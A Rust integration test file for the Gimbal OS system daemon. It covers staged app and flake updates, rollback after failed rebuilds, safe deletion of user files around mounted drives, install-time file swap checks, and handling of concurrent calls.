const FLAKE_NEW: &str = "6d2163310c9f7ae9d1e3b2e879c561ee0ae8510c";

/// PengVIn installed at one commit and a later one staged by the weekly run.
fn staged_flake(name: &str) -> Setup {
    let s = updating(name);
    std::fs::write(s.dir.join("state/remote-rev"), NEW).unwrap();
    let o = s.with(async |c| {
        c.install_flake(&flake_app(FLAKE_OLD, 100), |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    let o = s.with(async |c| {
        c.stage_flakes(&[flake_app(FLAKE_NEW, 200)], |_| {})
            .await
            .unwrap()
    });
    assert!(o.ok, "{}", o.message);
    s
}

#[test]
fn a_staged_flake_goes_in_with_update_now() {
    let s = staged_flake("flake-update");
    let rev = |s: &Setup| s.apps().flake("flake-pengvin").unwrap().rev.clone();
    let p = s.with(async |c| c.prepare(|_| {}).await.unwrap());
    assert_eq!(
        p.message,
        "Gimbal OS bbbbbbb is prepared, with updates for PengVIn 6d21633."
    );
    // A failed rebuild puts the old commit back; the update stays ready.
    std::fs::write(s.dir.join("state/switch-fails"), "").unwrap();
    let failed = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(!failed.ok);
    assert!(
        failed.message.starts_with("The update failed."),
        "it got as far as the rebuild: {}",
        failed.message
    );
    assert_eq!(rev(&s), FLAKE_OLD);
    assert_eq!(locked_rev(&s), OLD);
    assert_eq!(staged(&s).ids(), ["flake-pengvin"]);
    std::fs::remove_file(s.dir.join("state/switch-fails")).unwrap();
    let up = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(up.ok, "{}", up.message);
    assert!(
        up.message.ends_with("Also updated: PengVIn 6d21633."),
        "{}",
        up.message
    );
    assert_eq!(rev(&s), FLAKE_NEW);
    assert_eq!(locked_rev(&s), NEW);
    assert!(staged(&s).is_empty());
}

#[test]
fn a_staged_flake_goes_in_when_gimbal_os_has_nothing_newer() {
    let s = staged_flake("flake-same-os");
    std::fs::write(s.dir.join("state/remote-rev"), OLD).unwrap();
    std::fs::write(s.dir.join("state/next-lock"), lock(OLD, "nixold")).unwrap();
    assert!(s.with(async |c| c.prepare(|_| {}).await.unwrap()).ok);
    let up = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert_eq!(up.message, "Your apps are updated: PengVIn 6d21633.");
    assert_eq!(s.apps().flake("flake-pengvin").unwrap().rev, FLAKE_NEW);
}

#[test]
fn a_staged_flake_that_doesnt_build_is_left_out_of_the_prepare() {
    // The project's build fails under names that aren't the app's id, and
    // Nix says so in its real words (fake-nix).
    let s = staged_flake("flake-nobuild");
    std::fs::write(s.dir.join("state/flake-fails"), FLAKE_NEW).unwrap();
    let p = s.with(async |c| c.prepare(|_| {}).await.unwrap());
    assert!(p.ok, "{}", p.message);
    assert_eq!(
        p.message,
        "Gimbal OS bbbbbbb is prepared. PengVIn 6d21633 didn't build, so it was left out."
    );
    let st = prepared(&s);
    assert!(st.ok && st.apps.is_empty());
    assert_eq!(st.left_out[0].id, "flake-pengvin");
    assert!(staged(&s).is_empty());
    let up = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(up.ok, "{}", up.message);
    assert_eq!(s.apps().flake("flake-pengvin").unwrap().rev, FLAKE_OLD);
}

#[test]
fn a_flake_left_out_beside_another_update_keeps_its_installed_commit() {
    let s = staged_flake("flake-nobuild-two");
    std::fs::write(s.dir.join("state/flake-fails"), FLAKE_NEW).unwrap();
    let deb = s.deb("zoom", "1.0", "amd64");
    let o = s.with(async |c| c.install_deb(&deb, "", |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    let files = vec![(
        s.deb("zoom", "2.0", "amd64"),
        "deb".to_string(),
        String::new(),
    )];
    let o = s.with(async |c| c.stage_updates(&files, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    let p = s.with(async |c| c.prepare(|_| {}).await.unwrap());
    assert_eq!(
        p.message,
        "Gimbal OS bbbbbbb is prepared, with updates for zoom for tests 2.0. PengVIn 6d21633 didn't build, so it was left out."
    );
    let built = Apps::parse(Some(
        &std::fs::read_to_string(s.dir.join("state/built-apps.json")).unwrap(),
    ))
    .unwrap();
    assert_eq!(built.flake("flake-pengvin").unwrap().rev, FLAKE_OLD);
    assert_eq!(built.deb("zoom").unwrap().version, "2.0");
}

#[test]
fn an_app_update_whose_file_is_gone_never_stops_gimbal_os() {
    let s = updating("staged-gone");
    std::fs::write(s.dir.join("state/remote-rev"), NEW).unwrap();
    for id in ["zoom", "slack", "vibe"] {
        let deb = s.deb(id, "1.0", "amd64");
        let o = s.with(async |c| c.install_deb(&deb, "", |_| {}).await.unwrap());
        assert!(o.ok, "{}", o.message);
    }
    let stage = |s: &Setup| {
        let files: Vec<_> = ["zoom", "slack", "vibe"]
            .iter()
            .map(|id| (s.deb(id, "2.0", "amd64"), "deb".to_string(), String::new()))
            .collect();
        let o = s.with(async |c| c.stage_updates(&files, |_| {}).await.unwrap());
        assert!(o.ok, "{}", o.message);
    };
    stage(&s);
    assert!(s.with(async |c| c.prepare(|_| {}).await.unwrap()).ok);
    // One lost its root, the other's file itself went.
    std::fs::remove_file(s.dir.join("gcroots/staged-zoom")).unwrap();
    std::fs::remove_file(s.root("staged-slack").unwrap()).unwrap();
    let up = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(up.ok, "{}", up.message);
    assert_eq!(locked_rev(&s), NEW);
    assert!(
        up.message.ends_with(
            "Also updated: vibe for tests 2.0. The updates for zoom for tests 2.0 and slack for tests 2.0 couldn't be found, so they were left out. Gimbal downloads them again with the next weekly check."
        ),
        "{}",
        up.message
    );
    assert_eq!(s.apps().deb("vibe").unwrap().version, "2.0");
    assert_eq!(s.apps().deb("zoom").unwrap().version, "1.0");
    assert_eq!(s.apps().deb("slack").unwrap().version, "1.0");
    assert!(staged(&s).is_empty(), "the weekly run gets them again");

    // The nightly prepare doesn't build with a file that's gone either, and
    // with nothing else to install, Update now still says what happened.
    std::fs::write(s.dir.join("state/next-lock"), lock(NEW, "nixnew")).unwrap();
    stage(&s);
    std::fs::remove_file(s.dir.join("gcroots/staged-zoom")).unwrap();
    let p = s.with(async |c| c.prepare(|_| {}).await.unwrap());
    assert_eq!(p.message, "Updates for slack for tests 2.0 are prepared.");
    std::fs::remove_file(s.dir.join("gcroots/staged-slack")).unwrap();
    let up = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(up.ok, "{}", up.message);
    assert!(
        up.message.starts_with("Gimbal OS is already up to date")
            && up.message.ends_with(
                "The update for slack for tests 2.0 couldn't be found, so it was left out. Gimbal downloads it again with the next weekly check."
            ),
        "{}",
        up.message
    );
    assert!(!s.dir.join("state/prepared/state.json").exists());
}

#[test]
fn going_back_keeps_the_files_of_updates_that_still_wait() {
    let s = Setup::with_profile("back-staged");
    std::fs::write(s.dir.join("config/flake.lock"), lock(OLD, "nixold")).unwrap();
    std::fs::write(s.dir.join("state/next-lock"), lock(NEW, "nixnew")).unwrap();
    std::fs::write(s.dir.join("state/remote-rev"), NEW).unwrap();
    for id in ["zoom", "slack"] {
        let deb = s.deb(id, "1.0", "amd64");
        let o = s.with(async |c| c.install_deb(&deb, "", |_| {}).await.unwrap());
        assert!(o.ok, "{}", o.message);
    }
    let files: Vec<_> = ["zoom", "slack"]
        .iter()
        .map(|id| (s.deb(id, "2.0", "amd64"), "deb".to_string(), String::new()))
        .collect();
    let o = s.with(async |c| c.stage_updates(&files, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert!(s.with(async |c| c.prepare(|_| {}).await.unwrap()).ok);
    let file = s.root("staged-zoom").unwrap();

    // The system before Slack: Zoom's update still is one, Slack's isn't.
    let o = s.with(async |c| c.go_back(2, |_| {}).await.unwrap());
    assert!(o.ok, "{}", o.message);
    assert_eq!(s.apps().deb("zoom").unwrap().version, "1.0");
    assert!(s.apps().deb("slack").is_none());
    assert_eq!(s.root("staged-zoom"), Some(file));
    assert_eq!(staged(&s).ids(), ["zoom"]);
    assert_eq!(s.root("staged-slack"), None);

    assert!(s.with(async |c| c.prepare(|_| {}).await.unwrap()).ok);
    let up = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(up.ok, "{}", up.message);
    assert!(
        up.message.ends_with("Also updated: zoom for tests 2.0."),
        "{}",
        up.message
    );
    assert_eq!(s.apps().deb("zoom").unwrap().version, "2.0");
}

#[test]
fn deleting_a_persons_files_never_reaches_a_drive_mounted_there() {
    use gm_core::users::{Person, UsersFile};
    let s = Setup::new("users-mount");
    let with_ada = UsersFile {
        version: 1,
        name: None,
        people: vec![Person {
            username: "ada".into(),
            name: "Ada".into(),
            admin: false,
        }],
        autologin: None,
    };
    let none = UsersFile {
        people: vec![],
        ..with_ada.clone()
    };
    let set = |f: &UsersFile, delete: &[String]| {
        s.with(async |c| {
            c.set_users(&f.to_json(), "", delete, &[], |_| {})
                .await
                .unwrap()
        })
    };
    assert!(set(&with_ada, &[]).ok);
    let photo = s.dir.join("home/ada/My Media/2019.jpg");
    std::fs::create_dir_all(photo.parent().unwrap()).unwrap();
    std::fs::write(&photo, "irreplaceable").unwrap();
    let home = std::fs::canonicalize(s.dir.join("home/ada")).unwrap();
    let table = |at: &str, kind: &str| {
        let at = format!("{}{at}", home.display()).replace(' ', "\\040");
        format!("{ROOT_MOUNT}40 26 8:17 / {at} rw,relatime shared:9 - {kind} /dev/sdb1 rw\n")
    };
    let rebuilds = s.rebuild_count();

    // A drive inside it, one that mounts when it's opened, and the home
    // itself on a drive of its own: refused before anything changes.
    for (at, kind) in [
        ("/My Media", "ext4"),
        ("/My Media", "autofs"),
        ("", "btrfs"),
    ] {
        std::fs::write(s.dir.join("mountinfo"), table(at, kind)).unwrap();
        let o = set(&none, &["ada".into()]);
        assert!(!o.ok, "{at} {kind}: {}", o.message);
        assert_eq!(
            o.message,
            format!(
                "ada's files can't be deleted: a drive is mounted at {}{at}. Take the drive off in Settings → Drives first. Nothing was changed.",
                home.display()
            )
        );
        assert!(photo.exists());
        assert_eq!(s.rebuild_count(), rebuilds, "nothing was rebuilt");
        assert!(s.config_file("users.json").unwrap().contains("ada"));
    }
    // A mount table that can't be read isn't a yes either.
    std::fs::remove_file(s.dir.join("mountinfo")).unwrap();
    let o = set(&none, &["ada".into()]);
    assert!(!o.ok && photo.exists(), "{}", o.message);
    // One whose name only starts the same is another folder.
    std::fs::write(s.dir.join("mountinfo"), table("-old", "ext4")).unwrap();

    // Mounted while the system was being rebuilt: checked again right
    // before deleting.
    std::fs::write(s.dir.join("state/slow"), "").unwrap();
    let o = s.with(async |c| {
        c.set_users(&none.to_json(), "", &["ada".into()], &[], |e| {
            if let Event::Log(l) = &e
                && l.contains("gimbal-system.drv")
            {
                std::fs::write(s.dir.join("mountinfo"), table("/My Media", "ext4")).unwrap();
            }
        })
        .await
        .unwrap()
    });
    assert!(!o.ok, "{}", o.message);
    assert!(
        o.message
            .starts_with("ada was removed, but their files weren't deleted: a drive is mounted at"),
        "{}",
        o.message
    );
    assert!(photo.exists());
}

/// "y" to a question, but only after `first` ran: something happens while
/// the person reads what's on screen.
struct Meanwhile<F: FnOnce()>(Option<F>, std::io::Cursor<Vec<u8>>);

impl<F: FnOnce()> std::io::Read for Meanwhile<F> {
    fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
        std::io::Read::read(&mut self.1, buf)
    }
}

impl<F: FnOnce()> std::io::BufRead for Meanwhile<F> {
    fn fill_buf(&mut self) -> std::io::Result<&[u8]> {
        if let Some(first) = self.0.take() {
            first();
        }
        self.1.fill_buf()
    }
    fn consume(&mut self, n: usize) {
        self.1.consume(n);
    }
}

#[test]
fn the_terminal_installs_the_file_it_checked_not_one_put_there_since() {
    let s = Setup::new("terminal-swap");
    let tar = |version: &str| {
        let root = s.dir.join(format!("tool-{version}"));
        std::fs::create_dir_all(&root).unwrap();
        let p = root.join("tool");
        std::fs::write(&p, gm_core::tarapp::testing::elf_head(62)).unwrap();
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o755)).unwrap();
        let tar = s.dir.join(format!("tool-{version}.tar"));
        let ok = Command::new("tar")
            .arg("-C")
            .arg(&s.dir)
            .arg("-cf")
            .arg(&tar)
            .arg(format!("tool-{version}"))
            .status()
            .unwrap();
        assert!(ok.success());
        tar
    };
    let files = [
        (
            s.deb("vibe", "2.0", "amd64"),
            s.deb("claude-desktop", "9.0", "amd64"),
            "vibe",
        ),
        (
            s.appimage("notes", "Notes", "2.0", 2),
            s.appimage("other", "Other", "9.0", 2),
            "notes",
        ),
        (tar("2.0"), tar("9.0"), "tool"),
    ];
    let opened = s.dir.join("cache/opened");
    let left = || std::fs::read_dir(&opened).map_or(0, |d| d.count());
    for (shown, other, id) in files {
        let bytes = std::fs::read(&shown).unwrap();
        // Another file under the same name, then the same file rewritten.
        for in_place in [false, true] {
            std::fs::write(&shown, &bytes).unwrap();
            let (to, from) = (shown.clone(), other.clone());
            let swap = move || {
                if in_place {
                    std::fs::write(&to, std::fs::read(&from).unwrap()).unwrap();
                } else {
                    let new = to.with_extension("new");
                    std::fs::copy(&from, &new).unwrap();
                    std::fs::rename(&new, &to).unwrap();
                }
            };
            let yes = Meanwhile(Some(swap), std::io::Cursor::new(b"y\n".to_vec()));
            let (code, out) =
                s.gimbal_reading(&["install", &shown.to_string_lossy()], Box::new(yes), true);
            assert_eq!(code, 0, "{out}");
            let kept = s
                .root(id)
                .unwrap_or_else(|| panic!("{id} isn't installed: {out}"));
            assert!(
                std::fs::read(kept).unwrap() == bytes,
                "{id} (in place: {in_place}): not the file that was checked"
            );
            assert_eq!(left(), 0, "its copy is gone");
            assert!(s.with(async |c| c.remove(id, |_| {}).await.unwrap()).ok);
        }
        std::fs::write(&shown, &bytes).unwrap();
        let (code, out) = s.gimbal_answering(&["install", &shown.to_string_lossy()], Some("n\n"));
        assert_ne!(code, 0, "{out}");
        assert_eq!(left(), 0, "nor after a no");
        assert_eq!(std::fs::read(&shown).unwrap(), bytes, "yours stays");
    }
    let apps = s.apps();
    assert!(apps.debs.is_empty() && apps.appimages.is_empty() && apps.tars.is_empty());
}

#[test]
fn going_back_puts_the_held_apps_back_too() {
    let s = Setup::with_profile("back-held");
    let install = |attr: &str, c: Channel| {
        s.with(async |cl| cl.install_nixpkgs(attr, "", c, |_| {}).await.unwrap())
    };
    let update = |rev: &str, unstable: &str| {
        std::fs::write(s.dir.join("state/next-lock"), rolling_lock(rev, unstable)).unwrap();
        let o = s.with(async |c| c.update(false, |_| {}).await.unwrap());
        assert!(o.ok, "{}", o.message);
    };
    let builds = |yes: bool| {
        let f = s.dir.join("state/latest-fixed");
        if yes {
            std::fs::write(f, "").unwrap();
        } else {
            std::fs::remove_file(f).unwrap();
        }
    };
    const HELD: &str = "apps-held.json";
    std::fs::write(s.dir.join("config/flake.lock"), rolling_lock(OLD, "uold")).unwrap();
    builds(true);
    assert!(install("orca-slicer", Channel::Latest).ok);
    builds(false);
    update(NEW, "unew");
    let (with_hold, held) = (s.generation(), s.config_file(HELD).unwrap());
    builds(true);
    const NEWER: &str = "ccccccc3333333333333333333333333333333333";
    update(NEWER, "unewer");
    let without = s.generation();
    assert!(s.config_file(HELD).is_none());

    // Back to the system it was held in, where it doesn't build.
    builds(false);
    let go = |n: u32| {
        let o = s.with(async |c| c.go_back(n, |_| {}).await.unwrap());
        assert!(o.ok, "{}", o.message);
    };
    go(with_hold);
    assert_eq!(s.config_file(HELD).as_ref(), Some(&held));
    let o = install("localsend", Channel::Stable);
    assert!(o.ok, "{}", o.message);
    // And to one without it: gone again.
    go(without);
    assert!(s.config_file(HELD).is_none());

    // A record from before held apps were kept in it says nothing about
    // them: today's file stays as it is.
    let record = s.dir.join(format!("state/generations/{with_hold}"));
    std::fs::remove_file(record.join(HELD)).unwrap();
    let mut r: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(record.join("record.json")).unwrap())
            .unwrap();
    r.as_object_mut().unwrap().remove("lookedFor");
    r["files"].as_array_mut().unwrap().retain(|f| f != HELD);
    std::fs::write(record.join("record.json"), r.to_string()).unwrap();
    std::fs::write(s.dir.join("config").join(HELD), &held).unwrap();
    go(with_hold);
    assert_eq!(s.config_file(HELD), Some(held));
}

/// Apps from a project's own flake come over with an export; one that can't
/// be used, or no longer builds, is named and never stops the rest.
#[test]
fn a_restore_brings_flake_apps_and_leaves_out_one_that_doesnt_build() {
    let s = Setup::new("restore-flakes");
    let named = |id: &str, name: &str, rev: &str| gm_core::apps::FlakeApp {
        id: id.into(),
        name: name.into(),
        ..flake_app(rev, 100)
    };
    let mut theirs = Apps::default();
    theirs.upsert_flake(named("flake-pengvin", "PengVIn", FLAKE_OLD));
    theirs.upsert_flake(named("flake-gone", "Gone Tool", FLAKE_NEW));
    theirs.upsert_flake(gm_core::apps::FlakeApp {
        url: "path:/etc".into(),
        ..named("flake-local", "Local Tool", FLAKE_OLD)
    });
    let gone = s.dir.join("state/flake-fails");
    std::fs::write(&gone, FLAKE_NEW).unwrap();
    let file = s.dir.join("apps-export.json");
    std::fs::write(&file, theirs.to_json()).unwrap();
    let restore = || {
        let choices = vec![("apps.json".to_string(), std::fs::File::open(&file).unwrap())];
        s.with(async |c| c.restore_choices(&choices, &[], |_| {}).await.unwrap())
    };
    let o = restore();
    assert!(o.ok, "{}", o.message);
    assert_eq!(
        o.message,
        "Brought over: your apps. Gone Tool was left out: it couldn't be built from its project's own recipe. The build log is under Details. Local Tool was left out: Gimbal only installs flakes from GitHub, GitLab, SourceHut or a git link over HTTPS, not path:/etc."
    );
    let ids = |s: &Setup| -> Vec<String> { s.apps().flakes.iter().map(|f| f.id.clone()).collect() };
    assert_eq!(ids(&s), ["flake-pengvin"]);
    assert_eq!(s.rebuild_count(), 1);
    // This computer's own stay at the commit they have.
    std::fs::remove_file(&gone).unwrap();
    let here = s.with(async |c| {
        c.install_flake(&flake_app(FLAKE_NEW, 200), |_| {})
            .await
            .unwrap()
    });
    assert!(here.ok, "{}", here.message);
    assert!(restore().ok);
    assert_eq!(ids(&s), ["flake-pengvin", "flake-gone"]);
    assert_eq!(s.apps().flake("flake-pengvin").unwrap().rev, FLAKE_NEW);
}

/// Two calls that reach gimbald together: one runs, the other is told to
/// wait, and says nothing else happened.
#[test]
fn of_two_calls_at_the_same_moment_only_one_runs() {
    for (i, gap) in [0u64, 0, 0, 1, 1, 2].into_iter().enumerate() {
        let s = Setup::new(&format!("same-moment-{i}"));
        std::fs::write(s.dir.join("state/slow"), "").unwrap();
        let broken = s.deb("broken", "1.0", "amd64");
        let (one, two) = s.with(async |c| {
            let c = std::rc::Rc::new(c);
            let ctx = glib::MainContext::ref_thread_default();
            let first = {
                let c = c.clone();
                ctx.spawn_local(async move {
                    c.install_nixpkgs("localsend", "", Channel::Stable, |_| {})
                        .await
                })
            };
            let second = ctx.spawn_local(async move {
                if gap > 0 {
                    glib::timeout_future(Duration::from_millis(gap)).await;
                }
                c.install_deb(&broken, "", |_| {}).await
            });
            (first.await.unwrap(), second.await.unwrap())
        });
        assert_eq!(
            [&one, &two].iter().filter(|r| r.is_err()).count(),
            1,
            "{gap} ms apart: {one:?} and {two:?}"
        );
        for refused in [&one, &two].into_iter().filter_map(|r| r.as_ref().err()) {
            assert!(
                refused.starts_with("Gimbal is already making a change"),
                "{refused}"
            );
        }
        if let Ok(o) = one {
            assert!(o.ok, "{}", o.message);
        }
        if let Ok(o) = two {
            assert!(!o.ok, "broken never installs: {}", o.message);
        }
        assert!(s.apps().deb("broken").is_none());
    }
}

/// A call that's refused for what it asked lets the next one in.
#[test]
fn a_refused_call_doesnt_keep_gimbald_busy() {
    use glib::variant::ToVariant;
    let s = Setup::new("refused-free");
    s.with(async |_| ());
    let none = Vec::<(String, String, String)>::new();
    let calls = [
        ("InstallNixpkgs", ("localsend", "", "weekly").to_variant()),
        ("InstallRecipe", ("tailscale", "", "weekly").to_variant()),
        ("InstallDeb", (glib::variant::Handle(0), "").to_variant()),
        (
            "InstallMany",
            (
                none,
                vec![(glib::variant::Handle(3), "deb", "", "x.deb")],
                "",
            )
                .to_variant(),
        ),
        ("SetPinned", (vec![("localsend", "glue")],).to_variant()),
    ];
    for (method, args) in calls {
        let refused = s.raw(async |bus| {
            bus.call_future(
                Some("io.github.kcanady21.Gimbal1"),
                "/io/github/kcanady21/Gimbal1",
                "io.github.kcanady21.Gimbal1",
                method,
                Some(&args),
                None,
                gio::DBusCallFlags::NONE,
                10_000,
            )
            .await
        });
        assert!(refused.is_err(), "{method}");
        let next = s.with(async |c| c.apply(|_| {}).await);
        assert!(next.as_ref().is_ok_and(|o| o.ok), "{method}: {next:?}");
    }
}

#[test]
fn keeping_a_flake_update_for_later_isnt_a_change() {
    let s = Setup::with_profile("flake-record");
    let install = s.with(async |c| {
        c.install_flake(&flake_app(FLAKE_OLD, 100), |_| {})
            .await
            .unwrap()
    });
    assert!(install.ok, "{}", install.message);
    let menu = || std::fs::read_to_string(s.dir.join("limine.conf")).unwrap();
    let before = (s.record(s.generation()), menu());
    assert_eq!(
        before.0.what,
        ["Installed PengVIn from its project's own recipe."]
    );
    let staged = s.with(async |c| {
        c.stage_flakes(&[flake_app(FLAKE_NEW, 200)], |_| {})
            .await
            .unwrap()
    });
    assert!(staged.ok, "{}", staged.message);
    assert_eq!((s.record(s.generation()), menu()), before);
}

#[test]
fn an_update_that_stops_early_puts_the_lock_back() {
    let s = updating("lock-back");
    let update = || s.with(async |c| c.update(false, |_| {}).await.unwrap());
    // apps.json from a newer Gimbal OS.
    std::fs::write(s.dir.join("config/apps.json"), "{\"version\": 99}").unwrap();
    let o = update();
    assert!(!o.ok, "{}", o.message);
    assert_eq!(locked_rev(&s), OLD);
    std::fs::remove_file(s.dir.join("config/apps.json")).unwrap();
    // A new lock nobody can read.
    std::fs::write(s.dir.join("state/next-lock"), "not a lock").unwrap();
    let o = update();
    assert_eq!(o.message, "The new lock file can't be read.");
    assert_eq!(locked_rev(&s), OLD);
    assert!(!s.dir.join("state/rebuilds").exists());
}

/// The rebuild program itself can't start: the same as a failed rebuild, for
/// every caller.
#[test]
fn a_rebuild_that_cant_start_puts_everything_back() {
    let s = updating("no-rebuild");
    let zoom = s.deb("zoom", "1.0", "amd64");
    assert!(
        s.with(async |c| c.install_deb(&zoom, "", |_| {}).await.unwrap())
            .ok
    );
    let (apps, root) = (s.config_file("apps.json"), s.root("zoom"));
    let rebuild = s.dir.join("nixos-rebuild");
    std::fs::remove_file(&rebuild).unwrap();
    let o = s.with(async |c| c.update(false, |_| {}).await.unwrap());
    assert!(!o.ok, "{}", o.message);
    assert_eq!(locked_rev(&s), OLD);
    let newer = s.deb("zoom", "2.0", "amd64");
    let mut log = String::new();
    let o = s.with(async |c| {
        c.install_deb(&newer, "", |e| {
            if let Event::Log(l) = e {
                log.push_str(&l);
            }
        })
        .await
        .unwrap()
    });
    assert!(!o.ok);
    assert!(o.message.contains("Nothing was changed"), "{}", o.message);
    assert!(log.contains("couldn't start"), "{log}");
    assert_eq!((s.config_file("apps.json"), s.root("zoom")), (apps, root));
    let o = s.with(async |c| c.set_keyboard("us", "workman", |_| {}).await.unwrap());
    assert!(!o.ok);
    assert_eq!(s.config_file("keyboard.json"), None);
}
